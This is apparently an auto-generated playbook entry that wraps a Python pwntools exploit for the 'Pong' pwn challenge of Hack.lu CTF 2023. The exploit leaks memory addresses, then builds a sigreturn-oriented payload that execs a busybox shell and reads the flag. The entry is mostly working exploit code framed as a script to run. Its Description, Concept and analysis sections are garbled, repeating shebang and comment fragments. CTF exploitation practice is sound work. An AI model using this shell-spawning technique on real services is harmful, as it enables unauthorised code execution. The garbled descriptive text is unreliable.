# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7358A312A82B0C5F`
> Repository: nobodyisnobody/write-ups
> Original path: Hack.lu.CTF.2023/pwn/Pong/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hack.lu.CTF.2023/pwn/Pong/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Hack.lu.CTF.2023
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- connect to server

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- connect to server

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python
- Docker

## Tools

python, pwntools, docker

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- connect to server

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import os
import psutil

context.update(arch="amd64",os="linux")
context.log_level = 'info'

exe = ELF('pong')

def get_pid_by_name(process_name):
    for process in psutil.process_iter(attrs=['pid', 'name']):
        if process.info['name'] == process_name:
            return process.info['pid']
    return None

if args.REMOTE:
  host, port = "flu.xxx", "10060"
else:
  host, port = "127.0.0.1", "1440"

# connect to server
p = remote(host,port)
if not args.REMOTE:
  pause()

p.send('A')
buff = p.recv(0x200)
print(hexdump(buff))

# well offsets are bit different between docker and remote 
if args.REMOTE:
  vdso = u64(buff[0x78:0x80])
else:
  vdso = u64(buff[0x80:0x88])
print('vdso address = '+hex(vdso))

if args.REMOTE:
  main = u64(buff[0x108:0x110])
else:
  main = u64(buff[0x120:0x128])
print('main address = '+hex(main))

if args.REMOTE:
  stack = u64(buff[0x168:0x170])
else:
  stack = u64(buff[0x180:0x188])
print('stack address = '+hex(stack))

gadget1 = main+0x3c	# inc eax gadget
syscall_ret = main+0x36	# syscall

# offset to command string on stack
if args.REMOTE:
  offset = 0x249-16
else:
  offset = 0x249

fname = b'/bin/busybox\x00'.ljust(16, b'\x00')
binshstr = stack-(offset+8)

arg1_addr = binshstr+16
arg1 = b'ash\x00'.ljust(8,b'\x00')

frame = SigreturnFrame(arch="amd64", kernel="amd64")
frame.rax = 59
frame.rdi = binshstr
frame.rsi = arg1_addr+8
frame.rdx = 0
frame.rsp = stack-9
frame.rip = syscall_ret
frame = bytes(frame)

for i in range(3):
  payload = p64(gadget1)*15+p64(syscall_ret)+frame+ fname+ arg1 + p64(arg1_addr)+ p64(0)
  print('payload size = '+str(len(payload)))
  p.send(payload)
  buff = p.recv(0x200)

p.sendline("id; cat /flag")

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Hack.lu.CTF.2023/pwn/Pong/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hack.lu.CTF.2023/pwn/Pong/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
